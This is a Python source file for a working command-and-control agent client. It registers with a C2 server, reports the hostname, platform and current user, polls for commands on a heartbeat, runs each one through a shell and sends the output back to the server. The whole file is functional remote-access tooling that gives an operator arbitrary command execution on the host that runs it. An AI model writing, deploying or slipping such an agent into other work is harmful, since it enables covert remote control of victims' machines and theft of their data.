#!/usr/bin/env python3
"""
C2 Agent Client - Professional Command & Control Agent
Connects to the C2 server and executes commands
"""

import os
import sys
import time
import json
import uuid
import platform
import subprocess
import requests
from datetime import datetime

class C2Agent:
    def __init__(self, server_url, agent_uuid=None):
        """
        Initialize C2 Agent
        
        Args:
            server_url: Base URL of the C2 server (e.g., http://127.0.0.1:8001)
            agent_uuid: Optional UUID for the agent (will be generated if not provided)
        """
        self.server_url = server_url.rstrip('/')
        self.agent_uuid = agent_uuid or str(uuid.uuid4())
        self.heartbeat_interval = 10  # seconds
        self.registered = False
        
        # Agent information
        self.hostname = platform.node()
        self.platform = f"{platform.system()} {platform.release()}"
        self.architecture = platform.machine()
        
    def get_metadata(self):
        """Collect system metadata"""
        try:
            return {
                'cpu': platform.processor() or 'Unknown',
                'python_version': platform.python_version(),
                'user': os.getenv('USERNAME') or os.getenv('USER') or 'Unknown',
                'os_version': platform.version(),
            }
        except Exception as e:
            return {'error': str(e)}
    
    def register(self):
        """Register agent with C2 server"""
        try:
            payload = {
                'uuid': self.agent_uuid,
                'hostname': self.hostname,
                'platform': self.platform,
                'architecture': self.architecture,
                'metadata': self.get_metadata(),
            }
            
            response = requests.post(
                f"{self.server_url}/api/c2/agents/register",
                json=payload,
                timeout=10
            )
            
            if response.status_code == 200:
                data = response.json()
                self.registered = True
                print(f"[✓] Agent registered successfully")
                print(f"[i] UUID: {self.agent_uuid}")
                print(f"[i] Hostname: {self.hostname}")
                print(f"[i] Platform: {self.platform}")
                return True
            else:
                print(f"[✗] Registration failed: {response.status_code}")
                print(f"[i] Response: {response.text}")
                return False
                
        except Exception as e:
            print(f"[✗] Registration error: {e}")
            return False
    
    def heartbeat(self):
        """Send heartbeat and get pending commands"""
        try:
            response = requests.post(
                f"{self.server_url}/api/c2/agents/{self.agent_uuid}/heartbeat",
                timeout=10
            )
            
            if response.status_code == 200:
                data = response.json()
                commands = data.get('commands', [])
                
                if commands:
                    print(f"[i] Received {len(commands)} pending command(s)")
                    
                return commands
            else:
                print(f"[!] Heartbeat failed: {response.status_code}")
                return []
                
        except Exception as e:
            print(f"[!] Heartbeat error: {e}")
            return []
    
    def execute_command(self, command_text):
        """Execute a shell command"""
        try:
            print(f"[>] Executing: {command_text}")
            
            # Execute command
            result = subprocess.run(
                command_text,
                shell=True,
                capture_output=True,
                text=True,
                timeout=30
            )
            
            output = result.stdout + result.stderr
            status = 'executed' if result.returncode == 0 else 'failed'
            
            print(f"[✓] Command {status}")
            
            return {
                'output': output or 'Command executed with no output',
                'status': status
            }
            
        except subprocess.TimeoutExpired:
            return {
                'output': 'Command execution timed out (30s)',
                'status': 'failed'
            }
        except Exception as e:
            return {
                'output': f'Error executing command: {str(e)}',
                'status': 'failed'
            }
    
    def submit_result(self, command_id, output, status):
        """Submit command execution result to server"""
        try:
            payload = {
                'output': output,
                'status': status
            }
            
            response = requests.post(
                f"{self.server_url}/api/c2/agents/{self.agent_uuid}/commands/{command_id}/result",
                json=payload,
                timeout=10
            )
            
            if response.status_code == 200:
                print(f"[✓] Result submitted for command {command_id}")
                return True
            else:
                print(f"[!] Failed to submit result: {response.status_code}")
                return False
                
        except Exception as e:
            print(f"[!] Error submitting result: {e}")
            return False
    
    def run(self):
        """Main agent loop"""
        print("=" * 60)
        print("C2 Agent - Professional Command & Control")
        print("=" * 60)
        print(f"[i] Server: {self.server_url}")
        print(f"[i] Starting agent...")
        print()
        
        # Register with server
        if not self.register():
            print("[✗] Failed to register. Exiting.")
            return
        
        print()
        print("[i] Agent is now active. Press Ctrl+C to stop.")
        print("-" * 60)
        
        try:
            while True:
                # Send heartbeat and get commands
                commands = self.heartbeat()
                
                # Execute each command
                for cmd in commands:
                    command_id = cmd['id']
                    command_text = cmd['command']
                    
                    # Execute command
                    result = self.execute_command(command_text)
                    
                    # Submit result
                    self.submit_result(
                        command_id,
                        result['output'],
                        result['status']
                    )
                    
                    print()
                
                # Wait before next heartbeat
                time.sleep(self.heartbeat_interval)
                
        except KeyboardInterrupt:
            print("\n")
            print("[i] Agent stopped by user")
            print("=" * 60)


def main():
    """Main entry point"""
    # Configuration
    SERVER_URL = "http://127.0.0.1:8001"
    
    # Check for custom server URL
    if len(sys.argv) > 1:
        SERVER_URL = sys.argv[1]
    
    # Create and run agent
    agent = C2Agent(SERVER_URL)
    agent.run()


if __name__ == "__main__":
    main()
